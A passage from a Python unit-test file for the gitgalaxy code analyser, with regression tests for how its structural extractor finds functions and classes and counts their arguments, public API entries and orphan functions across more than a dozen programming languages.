        "\treturn nil, nil\n"  # 21
        "}\n"  # 22
        "\n"  # 23
        "func adder(base int) func(int) int {\n"  # 24
        "\treturn func(x int) int { return base + x }\n"  # 25
        "}\n"  # 26
    )
    detector = StructuralExtractor("go", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    by_name = {fn["name"]: fn for fn in result.get("functions", [])}
    expected_spans = {
        "parse": (1, 6),
        "Start": (8, 10),
        "Map": (12, 15),
        "connect": (17, 22),
        "adder": (24, 26),
    }
    spans = {name: (fn["start_line"], fn["end_line"]) for name, fn in by_name.items()}
    assert spans == expected_spans, f"expected {expected_spans}, got {spans}"
    assert by_name["connect"]["args"] == 2, f"connect: expected args=2, got {by_name['connect']['args']}"


def test_objectivec_args_body_lookalikes_excluded_by_signature_bound():
    """
    #1335: `_slice_by_braces`'s objc branches now bound `args_pattern.search`
    to the method's own signature text (up through its opening `{`/`;`), via
    `_calculate_block_metrics`'s `args_search_text` param -- never the whole
    body. Before this, `args_pattern.search(block)` scanned the ENTIRE
    function body, so once a method's own signature didn't match any args
    branch (a genuinely zero-arg method, or -- pre-#1335 -- an untyped
    keyword-message param), the search fell through and matched the first
    C-style-shaped call/statement found later in the body instead.

    This test pins the exact confirmed corpus shapes from #1335:
    - `Anchor.m`'s `- free { if (Address) free(Address); ... }` must
      measure 0 args, not 1 borrowed from the body's own `free(Address)`
      call.
    - `HyperManager.m`'s `- closeOthers:sender { ... printf("...", w); ... }`
      (1 real untyped param) must measure 1, not 2 borrowed from the
      unrelated `printf(...)` call's 2 comma-separated arguments.
    - A ternary inside the body (`cond ? isOn : isOff`), and a keyword-
      message SEND inside the body (`[self doThing:a withB:b];`) -- both of
      which the args regex CAN still match in isolation (see
      test_objectivec.py's
      test_objc_args_known_limitation_body_lookalikes_shielded_by_pipeline)
      -- must not be reachable at all once bounded to the signature.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "@implementation Anchor\n"
        "- free {\n"
        "    if (Address) free(Address);\n"
        "}\n"
        "@end\n"
        "\n"
        "@implementation HyperManager\n"
        "- closeOthers:sender {\n"
        '    printf("%d", w);\n'
        "}\n"
        "- flagCheck {\n"
        "    BOOL isOn = flag ? isOn : isOff;\n"
        "}\n"
        "- notify {\n"
        "    [self doThing:a withB:b];\n"
        "}\n"
        "@end\n"
    )
    detector = StructuralExtractor("objective-c", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    found = {fn["name"]: fn["args"] for fn in result.get("functions", [])}
    assert found.get("free") == 0, f"expected free's args=0 (no body leak), got {found.get('free')}"
    assert found.get("closeOthers") == 1, (
        f"expected closeOthers's args=1 (own untyped param, no printf leak), got {found.get('closeOthers')}"
    )
    assert found.get("flagCheck") == 0, f"expected flagCheck's args=0 (no ternary leak), got {found.get('flagCheck')}"
    assert found.get("notify") == 0, (
        f"expected notify's args=0 (no keyword-message-send leak), got {found.get('notify')}"
    )


def test_objectivec_c_style_bare_statement_not_misidentified_as_function():
    """
    #1336: a bare two-token call/return statement (`return foo(x);`) must not
    be captured as a phantom function. Pre-fix this was "harmless" only
    because detector.py's brace-only fallback happened to drop any match with
    no `{` nearby -- a coincidence, not a guarantee (a distant unrelated `{`
    could still resurrect it, the same accidental-attribution bug #1336 fixes
    for real prototypes). Two independent layers now close this off: the
    regex-level "not a function" keyword shield (language_standards.py)
    prevents the match from happening at all, and even if it somehow did,
    `_slice_by_braces`'s bodyless-`;` rejection for group 2 would still
    refuse to attribute a body to it.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = "- (int)computeSomething {\n    return computeValue(1, 2);\n}\n"
    detector = StructuralExtractor("objective-c", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    found = {fn["name"] for fn in result.get("functions", [])}
    assert "computeValue" not in found, "bare `return foo(x);` statement misidentified as a function"
    assert "computeSomething" in found


def test_detector_haskell_multiclause_let_binding_dedups_to_one_node():
    """
    Regression test for #1564/#1565's follow-on: a multi-clause `let`
    binding declared inline in a `do` block, using Haskell's idiomatic
    alignment style where clause 2+ lines up under the bound NAME rather
    than under `let` itself:

        let isPandocCiteproc (JSONFilter f) = takeBaseName f == "pandoc-citeproc"
            isPandocCiteproc _              = False

    Confirmed on the real language-crucible pandoc corpus (App.hs:270-271).
    Before #1564, `func_start`'s "let" exclusion blocked clause 1 outright,
    so only clause 2 (which doesn't start with "let") ever matched --
    coincidentally producing one satellite, but only by omission, not by
    correct dedup. Fixing #1564 let clause 1 match too, which exposed a
    real bug in `_slice_by_indentation`'s haskell continuation-dedup: it
    required the SAME indent as the group's first clause to treat a later
    same-named match as an already-absorbed clause -- true for
    where/instance-block siblings (all flush at one column, #1442), but
    false here, since clause 2 sits deeper than clause 1's `let`. That
    produced two separate, overlapping FunctionNodes for one real function.
    The fix drops the indent-equality requirement (`start_idx <
    last_hs_group_end` alone is sufficient, since clause 1's own dedent-scan
    already proves clause 2 is body content nested inside it).
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "main = do\n"
        '  let isPandocCiteproc (JSONFilter f) = takeBaseName f == "pandoc-citeproc"\n'
        "      isPandocCiteproc _              = False\n"
        "  when (any isPandocCiteproc filters) $\n"
        '    report $ Deprecated "pandoc-citeproc filter"\n'
    )
    detector = StructuralExtractor("haskell", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    matches = [fn for fn in result.get("functions", []) if fn["name"] == "isPandocCiteproc"]
    assert len(matches) == 1, f"expected exactly one deduped isPandocCiteproc node, got {matches}"
    assert matches[0]["start_line"] == 2
    assert matches[0]["args"] == 1


def test_detector_haskell_guard_continuation_not_misread_as_equation():
    """
    Regression test for #2082: a guard's boolean condition spanning two
    physical lines, joined by `||`, must not have its continuation line
    misread as a fresh `name pattern... = expr` equation just because that
    continuation line independently looks like one.

    Confirmed on the real language-crucible pandoc corpus (Shared.hs:472-476):

        unEmojify :: [Inline] -> [Inline]
        unEmojify
          | extensionEnabled Ext_gfm_auto_identifiers exts ||
            extensionEnabled Ext_ascii_identifiers exts = walk unEmoji
          | otherwise = id

    `unEmojify` is the real function (correctly captured via its `::`
    signature). `extensionEnabled` on the continuation line is a CALL inside
    the ongoing `||` expression, not a definition -- before the fix, it
    independently satisfied the equation-form `func_start` alternative and
    was reported as a spurious second function.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "inlineListToIdentifier exts =\n"
        "  textToIdentifier exts . stringify . unEmojify\n"
        "  where\n"
        "    unEmojify :: [Inline] -> [Inline]\n"
        "    unEmojify\n"
        "      | extensionEnabled Ext_gfm_auto_identifiers exts ||\n"
        "        extensionEnabled Ext_ascii_identifiers exts = walk unEmoji\n"
        "      | otherwise = id\n"
    )
    detector = StructuralExtractor("haskell", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    names = [fn["name"] for fn in result.get("functions", [])]
    assert "extensionEnabled" not in names, f"guard continuation misread as a function: {names}"
    assert "unEmojify" in names


def test_count_haskell_type_arrows_helper():
    """
    Direct unit coverage for `_count_haskell_type_arrows`, the Haskell
    curried-arity counter (#1209): counts top-level "->" occurrences after
    skipping any typeclass-constraint clause, ignoring an arrow nested
    inside a higher-order parameter's own parenthesized function type.
    """
    detector = StructuralExtractor("haskell", {"haskell": {"rules": {}}})
    cases = [
        ("IO ()", 0),
        ("Int -> Int -> Int", 2),
        ("Show a => a -> String", 1),
        ("(Int -> Int) -> Int -> Int", 2),
    ]
    for args_str, expected in cases:
        actual = detector._count_haskell_type_arrows(args_str)
        assert actual == expected, f"_count_haskell_type_arrows({args_str!r}) == {actual}, expected {expected}"


def test_detector_zig_single_quote_bound_prevents_cross_line_swallow():
    """
    Regression test for issue #1426: zig's char literals ('a', '\\n',
    '\\u{1F600}') are short-lived like rust's, but _build_brace_safe_stream's
    single-quote pattern used to be unbounded for zig. A real contraction/
    possessive apostrophe in prose (e.g. inside a zig `\\\\`-prefixed
    multi-line string literal, never shielded at all) reached that unbounded
    pattern as an unpaired `'`, which then greedily searched forward for the
    NEXT unrelated `'` -- blanking every real `{`/`}` in between, including a
    real function's own opening brace. That single swallowed `{` desyncs the
    brace-depth counter for the rest of the file: whichever function's body
    search was already in flight never finds its real closing brace and
    swallows everything until some later, unrelated `}` happens to
    rebalance the count. Confirmed on this exact corpus shape
    (language-crucible's zig/main.zig): a `wasi_cwd`-shaped function ahead
    of the apostrophe swallowed the rest of the file, hiding every function
    after it (`ZigClang_main` and friends included).
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "fn wasi_cwd() void {\n"
        "    doStuff();\n"
        "}\n"
        "\n"
        'const usage = "" ++\n'
        "    \\\\  detect-cpu   Compare Zig's CPU feature detection\n"
        "    \\\\  llvm-ints    Dump a list of things\n"
        ";\n"
        "\n"
        "pub fn log(\n"
        "    comptime level: u8,\n"
        ") void {\n"
        "    doLogging();\n"
        "}\n"
        "\n"
        "extern fn ZigClang_main(argc: c_int) c_int;\n"
    )
    detector = StructuralExtractor("zig", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["zig"]["rules"]
    satellites, _ = detector._slice_by_braces(code, "zig", rules, 0, {})
    names = [s["name"] for s in satellites]
    assert "wasi_cwd" in names, f"wasi_cwd's own body should stay bounded to itself: {names}"
    assert "log" in names, f"log must not be swallowed by wasi_cwd's body: {names}"
    wasi_cwd = next(s for s in satellites if s["name"] == "wasi_cwd")
    assert wasi_cwd["loc"] <= 3, f"wasi_cwd's body must not swallow the rest of the file: loc={wasi_cwd['loc']}"


def test_detector_depth_aware_brace_idx():
    """
    Proves that a brace inside a parameter list does not prematurely end the signature
    scan and cause argument count truncation for TypeScript.
    """
    opt = StructuralExtractor("typescript", MOCK_LANG_DEFS)
    # Give the mock some TS rules
    opt.languages["typescript"]["rules"]["func_start"] = re.compile(
        r"^[ \t]*(?:function\s+)?([a-zA-Z_$][\w$]*)\s*\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*\)\s*\{", re.M
    )
    opt.languages["typescript"]["rules"]["args"] = re.compile(
        r"([a-zA-Z_$][\w$]*)\s*(\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*\))"
    )
    code = "function test_func(options: { url: string, cb: () => void }) {\n    return 1;\n}\n"
    res = opt.splice(code, "")
    assert len(res["functions"]) == 1
    # Without depth-aware brace_idx, the brace inside the options object would truncate the signature
    # causing args_pattern to fail. With it, it should correctly identify 1 arg.
    assert res["functions"][0]["args_count"] == 1


def test_detector_nested_parens_in_args():
    """
    Proves that the top level argument counting correctly tracks braces and brackets
    to prevent commas inside object literals from artificially inflating the argument count.
    """
    opt = StructuralExtractor("typescript", MOCK_LANG_DEFS)
    # The _count_top_level_args handles splitting.
    # An argument `options: { a: string, b: string }` should be counted as 1 argument, not 2.
    assert opt._count_top_level_args("(options: { a: string, b: string }, cb: (x, y) => void)") == 2
    assert opt._count_top_level_args("(arr: [1, 2, 3], nested: { x: [1, 2] })") == 2


def test_detector_nested_functions_in_signature_dropped():
    """
    Proves that the signature_end logic correctly skips nested functions
    (like f: (a: A) => B inside flatMap's signature) rather than treating them as top-level.
    """
    opt = StructuralExtractor("typescript", MOCK_LANG_DEFS)
    opt.languages["typescript"]["rules"]["func_start"] = re.compile(
        r"^[ \t]*([a-zA-Z_$][\w$]*)(?=[ \t\n]*:[ \t\n]*(?:<(?:[^<>]|<[^<>]*>)*>\s*)?(?:\((?:[^()]|\([^()]*\))*\)[^=;{]*=>|[a-zA-Z_$][\w$]*[ \t\n]*=>))",
        re.M,
    )
    opt.languages["typescript"]["rules"]["args"] = re.compile(r"")

    code = (
        "export const flatMap: {\n"
        "  <A, E2, B>(f: (a: A) => Either<E2, B>): <E1>(ma: Either<E1, A>) => Either<E1 | E2, B>\n"
        "} = dual\n"
    )
    # The regex would match `f` as a func_start, but the signature_end logic in `_slice_by_braces`
    # should prevent it from being extracted as a real satellite function.
    satellites, _ = opt._slice_by_braces(code, "typescript", opt.languages["typescript"]["rules"], 0, {})
    assert len(satellites) == 0, "Nested parameter function `f` should have been skipped by signature_end logic!"


def test_detector_m4_bracket_slicing_with_unbalanced_quotes():
    """
    Issue #2204: m4 macro bodies are bounded by `(` and `)`, but they can contain
    shell fragments with unbalanced quotes (e.g. `"` and `'`) that break Mode B's
    string shielding. They also use `[` and `]` to quote strings (which protects
    internal parentheses). The custom `_slice_by_m4_brackets` mode handles this.
    """
    from gitgalaxy.core.detector import StructuralExtractor
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = """
AC_DEFUN([AC_PROG_F77], [])

AC_DEFUN([MY_MACRO], [
    if test "$foo" = "bar("; then
        echo "unbalanced quote here -> '"
    fi
    # [ ( nested bracket paren ignored ) ]
])

AC_DEFUN([ANOTHER],
[
    echo "done"
])
"""
    extractor = StructuralExtractor("m4", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["m4"]["rules"]

    sats, _ = extractor._slice_by_m4_brackets(code, rules, 0, {})

    assert len(sats) == 3

    # Check names
    assert sats[0]["name"] == "AC_PROG_F77"
    assert sats[1]["name"] == "MY_MACRO"
    assert sats[2]["name"] == "ANOTHER"

    # Check exact lengths
    assert sats[0]["loc"] == 1
    assert sats[1]["loc"] == 6
    assert sats[2]["loc"] == 4


def test_detector_early_returns_do_not_clobber_worker_raw_imports():
    """#2638 regression: splice()'s early-return paths (markdown prose
    deflection, prose/structured-data empty return, empty code_stream,
    catastrophic-failure fallback) used to include a placeholder
    "raw_imports": [] in their LogicData. The worker merges splice output
    into its payload AFTER independently extracting dependencies via
    `_dependency_capture` (galaxyscope.py Phase 6), so the placeholder
    silently erased every dependency those paths' files had -- markdown's
    relative links being the first real casualty. splice() must not emit
    the key at all: dependency extraction is the worker's, not the
    detector's."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    # Markdown prose deflection path (real defs: lit rules live in comment_stream)
    md_detector = StructuralExtractor("markdown", LANGUAGE_DEFINITIONS)
    md_result = md_detector.splice("", "# Title\n[a](a.md)\n")
    assert "raw_imports" not in md_result, (
        "markdown prose-deflection splice() emitted a raw_imports placeholder; "
        "it would clobber Phase 6's link extraction in the worker payload merge"
    )

    # Empty code_stream early return (any code language)
    py_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    empty_result = py_detector.splice("", "")
    assert "raw_imports" not in empty_result, "empty-code_stream splice() emitted a raw_imports placeholder"


# ==============================================================================
# TEST: MODE C 2-LINE FLOOR EXEMPTION FOR YAML (#2649)
# ==============================================================================
def test_detector_yaml_single_line_step_survives_two_line_floor():
    """
    Regression for #2649: _slice_by_indentation drops any sliced block under
    2 lines unless the language is in a hardcoded exemption tuple. yaml was
    missing from that tuple, so every single-line GitHub Actions step
    (`- run: 'pytest'`) -- the dominant real-world form -- was silently
    dropped from the function census. A multi-line block-scalar step must
    keep working too.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    yaml_detector = StructuralExtractor("yaml", LANGUAGE_DEFINITIONS)
    code = "jobs:\n  build:\n    steps:\n      - run: pytest\n      - run: |\n          echo one\n          echo two\n"

    result = yaml_detector.splice(code_stream=code, comment_stream="", confidence=1.0)
    names = [f["name"] for f in result["functions"]]

    assert len(names) == 2, f"expected both the single-line and multi-line run: steps, got {names}"


# ==============================================================================
# TEST: WHICH ORPHANS THE api RULE ALREADY COUNTED (#2731)
# ==============================================================================
def test_detector_counts_orphans_the_api_rule_already_declared():
    """
    Regression for #2731: galaxyscope.py's Contextual Baseline Fix converts an
    imported file's orphans into API exposure, but had no way to ask whether the
    language's own `api` rule had already counted those same declarations -- so
    a function that is both declared public and uncalled was counted twice
    (keyword-rosetta's `data/go/a.go`: 3 exported, uncalled functions, api 6).

    `api_declared_orphans` is that missing number. Uses the REAL definitions:
    the whole point is the interaction with a language's actual api rule.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    go_detector = StructuralExtractor("go", LANGUAGE_DEFINITIONS)
    code = (
        "package main\n"
        "\n"
        "func ProbeGlobals(env int) int {\n"
        "    os.Getenv(env)\n"
        "    return env\n"
        "}\n"
        "\n"
        "func ProbeSafety(value int) int {\n"
        "    context.Context(value)\n"
        "    return value\n"
        "}\n"
    )

    result = go_detector.splice(code, "")

    assert result["equations"].get("unreferenced_by_name", 0) == 2, "both exported functions must census as orphans"
    assert result["equations"].get("api", 0) >= 2, "go's api rule must count both exported declarations"
    assert result["api_declared_orphans"] == 2, (
        "both orphans are declared public -- converting them again would double-count the same identifiers"
    )


def test_detector_api_declared_orphans_ignores_hits_outside_the_declaration():
    """
    #2731's overlap test is by NAME, not by span: an api hit that is not on the
    orphan's own declaration line is somebody else's public surface and must not
    suppress that orphan's conversion.

    C is the sharp case. Its api rule matches any non-`static` declaration-shaped
    line, including the local variable declarations inside a function body, so a
    span-containment test would call every orphan already-public. A `static`
    (file-local) function is not public surface at all: its conversion is the
    Contextual Baseline Fix's own business, and #2731 must leave it alone.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    c_detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)
    code = (
        "static void hidden_helper(void)\n"
        "{\n"
        "    int counter = 0;\n"
        "    counter++;\n"
        "}\n"
        "\n"
        "void exported_entry(void)\n"
        "{\n"
        "    int scratch = 0;\n"
        "    scratch++;\n"
        "}\n"
    )

    result = c_detector.splice(code, "")

    orphans = {f["name"] for f in result["functions"] if f.get("usage_status") == 1}
    assert orphans == {"hidden_helper", "exported_entry"}, (
        f"expected both functions to census as orphans, got {orphans}"
    )
    assert result["api_declared_orphans"] == 1, (
        "only the non-static declaration is public surface the api rule already counted -- "
        "the static one's body-local `int counter = 0;` api hit must not suppress it"
    )


def test_detector_api_declared_orphans_sees_hyphenated_cobol_names_2827():
    r"""
    #2827: the overlap test tokenized each api line with `\b\w+\b`, which
    cannot produce a token containing `-`, so a cobol paragraph named
    `PROBE-GLOBALS` -- declared public by its own `ENTRY 'PROBE-GLOBALS'` line
    -- was invisible to it, read as not-yet-counted, and the Contextual
    Baseline Fix credited it a second time (keyword-rosetta `data/cobol/a.cpy`:
    api_orphan_credit 3 where it should read 0). Fixture is that file's shape.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    cobol_detector = StructuralExtractor("cobol", LANGUAGE_DEFINITIONS)
    code = (
        "       COPY b.\n"
        "\n"
        "       77 REGION-ITEM PIC 9 GLOBAL.\n"
        "\n"
        "       PROBE-GLOBALS.\n"
        "           ENTRY 'PROBE-GLOBALS' USING ARGV-BLOCK.\n"
        "           DISPLAY REGION-ITEM.\n"
        "       PROBE-TEST.\n"
        "           ENTRY 'PROBE-TEST' USING ARGV-BLOCK.\n"
        "           DISPLAY REGION-ITEM.\n"
        "       PROBE-SAFETY.\n"
        "           ENTRY 'PROBE-SAFETY' USING ARGV-BLOCK.\n"
        "           DISPLAY REGION-ITEM.\n"
    )

    result = cobol_detector.splice(code, "")

    orphans = {f["name"] for f in result["functions"] if f.get("usage_status") == 1}
    assert orphans == {"PROBE-GLOBALS", "PROBE-TEST", "PROBE-SAFETY"}, (
        f"all three paragraphs are uncalled and must census as orphans, got {orphans}"
    )
    assert result["equations"].get("api", 0) == 3, "cobol's api rule counts the three ENTRY declarations"
    assert result["api_declared_orphans"] == 3, (
        "every orphan is named on an api-matched line (its own ENTRY) -- a `\\b\\w+\\b` tokenizer "
        "splits PROBE-GLOBALS into PROBE and GLOBALS and reads 0 here"
    )


def test_detector_api_declared_orphans_sees_hyphenated_scheme_export_2827():
    """
    #2827, the lisp shape: `(export probe-globals)` is the api hit and
    `probe-globals` is the orphan's real name. Same fix, same expectation.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    scheme_detector = StructuralExtractor("scheme", LANGUAGE_DEFINITIONS)
    code = (
        "(import b)\n"
        "(export probe-globals)\n"
        "(export probe-test)\n"
        "\n"
        "(define (probe-globals env)\n"
        "  env)\n"
        "\n"
        "(define (probe-test kit)\n"
        "  (test-assert kit))\n"
    )

    result = scheme_detector.splice(code, "")

    orphans = {f["name"] for f in result["functions"] if f.get("usage_status") == 1}
    assert orphans == {"probe-globals", "probe-test"}, f"got {orphans}"
    assert result["api_declared_orphans"] == 2, (
        "both orphans are named on their own `(export ...)` line; the old tokenizer saw only `export`, `probe`, `globals`"
    )


# ==============================================================================
# TEST: YACC NAMED-CLASS EXTRACTION USES %union, NOT THE GENERIC FALLBACK (#2644)
# ==============================================================================
def test_detector_yacc_class_extraction_ignores_embedded_c_structs():
    """
    Regression for #2644. yacc's `class_start` was `None`, so a grammar's one
    real compound type -- bison's `%union`, the C union spanning every rule's
    semantic value -- was invisible. Wiring that rule is only half the change:
    the named-class extractor consults a language's own `class_start` ONLY if
    the language is in `_CLASS_START_NAMED_EXTRACTION_LANGS`, otherwise it falls
    through to the legacy generic regex (`class|struct|interface|trait|enum`),
    which reads every `struct foo` declaration in a grammar's embedded C action
    code as a class -- 17 and 9 on the two real corpus grammars where the honest
    answer is 1 each.

    So this test pins the pair together: one `%union`, several ordinary C
    `struct` declarations around it, exactly one extracted class.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    yacc_detector = StructuralExtractor("yacc", LANGUAGE_DEFINITIONS)
    code = (
        "%union {\n"
        "\tchar\t*str;\n"
        "\tstruct\tfile_list *file;\n"
        "}\n"
        "%%\n"
        "file_spec:\n"
        "\tNAME {\n"
        "\t\tstruct file_list *fl;\n"
        "\t\tstruct device dev;\n"
        "\t\tnewfile($1);\n"
        "\t}\n"
        "\t;\n"
    )

    result = yacc_detector.splice(code, "")

    names = [c.get("name") for c in result.get("classes", [])]
    assert names == ["Anonymous_Class"], (
        f"expected exactly the %union block as the file's one class, got {names} -- "
        "yacc dropped off _CLASS_START_NAMED_EXTRACTION_LANGS and the generic "
        "fallback is reading embedded C structs as classes again"
    )
    assert result["equations"].get("class_start") == 1, "the %union directive must count once as a class_start signal"


def test_detector_yacc_grammar_without_a_union_declares_no_class():
    """
    #2644's other half: a grammar that uses `%define api.value.type` instead of
    `%union` (gnucobol's 18k-line parser.y does) genuinely has no compound type
    to declare. Its embedded C is still full of `struct` declarations -- 56 of
    them would surface as classes on the generic fallback -- so an honest zero
    here is what proves the language's own rule is the one being consulted.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    yacc_detector = StructuralExtractor("yacc", LANGUAGE_DEFINITIONS)
    code = (
        "%define api.value.type union\n"
        "%%\n"
        "statement:\n"
        "\tWORD {\n"
        "\t\tstruct cb_field *f;\n"
        "\t\tstruct cb_tree_common *x;\n"
        "\t\temit($1);\n"
        "\t}\n"
        "\t;\n"
    )

    result = yacc_detector.splice(code, "")

    assert result.get("classes") == [], f"a grammar with no %union must declare no class, got {result.get('classes')}"
    assert not result["equations"].get("class_start"), "no %union directive means no class_start signal"


# ==============================================================================
# #2727 / #2728: THE ORPHAN & DUPLICATE CENSUS
# ==============================================================================
def test_orphan_test_is_scoped_to_the_function_own_span():
    """#2727: an orphan is a function nothing outside its own definition names.

    The old test counted the name over the WHOLE code stream, so whether a
    function read as orphaned depended on how many times the language's syntax
    writes it. Ada closes with `end Probe_Globals;` and LiveCode ends a handler
    by name -- count 2 before anything calls it, so neither language could ever
    report an orphan (measured: livecode reported 3 across the crucible where
    the scoped test finds 127).
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    ada = StructuralExtractor("ada", LANGUAGE_DEFINITIONS)
    uncalled = "procedure Probe_Globals (Env : Integer) is\nbegin\n   null;\nend Probe_Globals;\n"
    assert ada.splice(uncalled, "")["equations"].get("unreferenced_by_name", 0) == 1, (
        "a procedure whose only other mention is its own `end Name;` is an orphan"
    )

    called = uncalled + "procedure Caller is\nbegin\n   Probe_Globals (1);\nend Caller;\n"
    eq = ada.splice(called, "")["equations"]
    assert eq.get("unreferenced_by_name", 0) == 1, (
        "a real call from another procedure must clear the flag -- only Caller stays orphaned"
    )


def test_orphan_test_discounts_a_declaration_that_falls_outside_the_span():
    """#2727, the correction the issue's own fix shape missed.

    The span does not reliably contain the function's declaration: shell's
    Mode-B spans start at the `{`, so a K&R `make_module()` on the PREVIOUS line
    sits outside its own body. Counting outside the span naively makes the
    declaration itself read as a reference and clears the flag -- measured on
    the crucible, ruby fell 51 -> 44 orphans that way, html 5 -> 2, shell 8 -> 3,
    all real ones lost. When the span holds no occurrence of the name, the
    definition site is outside it by construction, so exactly one outside
    occurrence is that declaration and is discounted.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    shell = StructuralExtractor("shell", LANGUAGE_DEFINITIONS)
    kr_style = 'make_module()\n{\n        MODULES="${MODULES} ${1}"\n}\n'
    assert shell.splice(kr_style, "")["equations"].get("unreferenced_by_name", 0) == 1, (
        "K&R shell function, never called: its own declaration line must not count as a reference"
    )

    called = kr_style + "make_module foo\n"
    assert shell.splice(called, "")["equations"].get("unreferenced_by_name", 0) == 0, (
        "a real invocation outside the body must still clear the flag"
    )


def test_orphan_test_finds_names_containing_non_word_characters():
    """#2727 fixes a third defect neither issue named.

    The old whole-file counter tokenized with `\\b\\w+\\b`, which cannot produce a
    token containing `-`, `:` or `.`. A name holding any of them therefore had a
    count of ZERO and satisfied `<= 1` unconditionally -- every C++ `Class::method`,
    PowerShell `Verb-Noun`, Tcl `::ns::proc`, Scheme/Lisp hyphenated define and
    COBOL paragraph in the corpus was classified as an orphan no matter how many
    times it was called. Measured on the language-crucible: cpp 1054 -> 720
    orphans, tcl 210 -> 148, powershell 56 -> 3, scheme 60 -> 10, abap 41 -> 8.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    scheme = StructuralExtractor("scheme", LANGUAGE_DEFINITIONS)
    # #2806: this used to name the function a second time with `(export
    # probe-globals)`, which does clear the flag today but for the wrong reason
    # -- an export is a visibility declaration, not a reference (#2774 built
    # `_visibility_export` for exactly that, and scheme is one of the two
    # languages that never got one: #2823). A real call keeps this test on the
    # defect it was written for -- that a hyphenated name can be matched at all.
    code = "(define (probe-globals env) env)\n(display (probe-globals 1))\n"
    assert scheme.splice(code, "")["equations"].get("unreferenced_by_name", 0) == 0, (
        "a hyphenated name named again elsewhere in the file is not an orphan"
    )

    uncalled = "(define (probe-globals env) env)\n"
    assert scheme.splice(uncalled, "")["equations"].get("unreferenced_by_name", 0) == 1, (
        "the same hyphenated name with nothing else naming it still is one"
    )


def test_closed_literal_capture_is_generated_not_hand_listed():
    """#2728: the igniter-keyword bucket set is derived from each language's own
    `func_start`, so it cannot drift away from what the slicer emits.

    A rule whose capture can produce an author-written identifier must yield the
    empty set -- that is what keeps the mechanism from swallowing real functions.
    """
    from gitgalaxy.core.detector import _closed_literal_capture
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    closed = {
        lang: _closed_literal_capture(rules["rules"]["func_start"].pattern)
        for lang, rules in LANGUAGE_DEFINITIONS.items()
        if rules.get("rules", {}).get("func_start") is not None
    }
    assert {lang for lang, names in closed.items() if names} == {"css", "dockerfile", "html", "yaml"}, (
        "exactly four languages have a func_start capture that is a closed keyword set"
    )
    assert {"RUN", "CMD", "ENTRYPOINT", "HEALTHCHECK"} <= closed["dockerfile"]
    # #2866: `keyframes` deliberately LEFT this set -- its capture is now the
    # @keyframes custom-ident (an author-written name the census walks), so only
    # the four bucket at-rules remain closed literals for css.
    assert {"media", "supports", "container", "layer"} <= closed["css"]
    assert "keyframes" not in closed["css"]
    assert {"script", "style"} <= closed["html"]
    # #2767: yaml joined this set deliberately. Its `func_start` keyword arm is
    # capture group 1 and excludes its own colon, precisely so an UNNAMED step
    # -- which still names itself after the matched keyword -- is censused the
    # way dockerfile's `RUN` is: by derivation from the rule. Before #2767 the
    # rule had no capture group at all, so yaml yielded the empty set here and
    # its thirteen identically-named `run` slices reached both censuses, to be
    # dropped only by the `len(func_name) > 3` guard #2768 removed.
    assert {"run", "script", "before_script", "after_script"} <= closed["yaml"]
    for lang in ("python", "go", "cobol", "assembly", "jcl"):
        assert not closed.get(lang, frozenset()), f"{lang} captures real identifiers -- must opt out"


def test_keyword_buckets_are_neither_duplicates_nor_orphans():
    """#2728: four same-bodied `RUN` instructions are one Dockerfile, not
    copy-pasted logic. `state_slop_duplicates` = 1 for dockerfile was the only
    nonzero duplicate cell across 46 corpus languages, and it was a phantom.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    docker = StructuralExtractor("dockerfile", LANGUAGE_DEFINITIONS)
    code = "FROM debian\nRUN apt-get update\nRUN apt-get update\nRUN apt-get update\nRUN apt-get update\n"
    eq = docker.splice(code, "")["equations"]
    assert not eq.get("duplicate_logic"), "identical RUN instructions are not duplicated functions"
    assert not eq.get("unreferenced_by_name"), "a RUN bucket is a keyword, and a keyword cannot be orphaned"


def test_mode_d_anchors_a_function_at_its_declaration_not_its_opening_brace():
    """#2758: Mode D's openers include the bare `{`, so a K&R-style shell
    function -- declaration on one line, brace on the next, which is how curl's
    own `initscript.sh` is written throughout -- reported `start_line` on the
    BRACE. The lookback at `_slice_by_keywords` already had to walk back a line
    to find the name; it recovered the name and left the position behind.

    `start_line` is not diagnostic-only: `sarif_recorder.py` uses it as the
    `locations` line of every SARIF result, and `spatial_correlation.py` builds
    each function's dampener window as `(start_line, end_line + 1)`, so a window
    starting one line late can miss a signal sitting on the declaration itself.

    Only the ANCHOR moves. The satellite's text still begins at the opener, so
    `loc` is unchanged -- asserted below, because that is what keeps the span
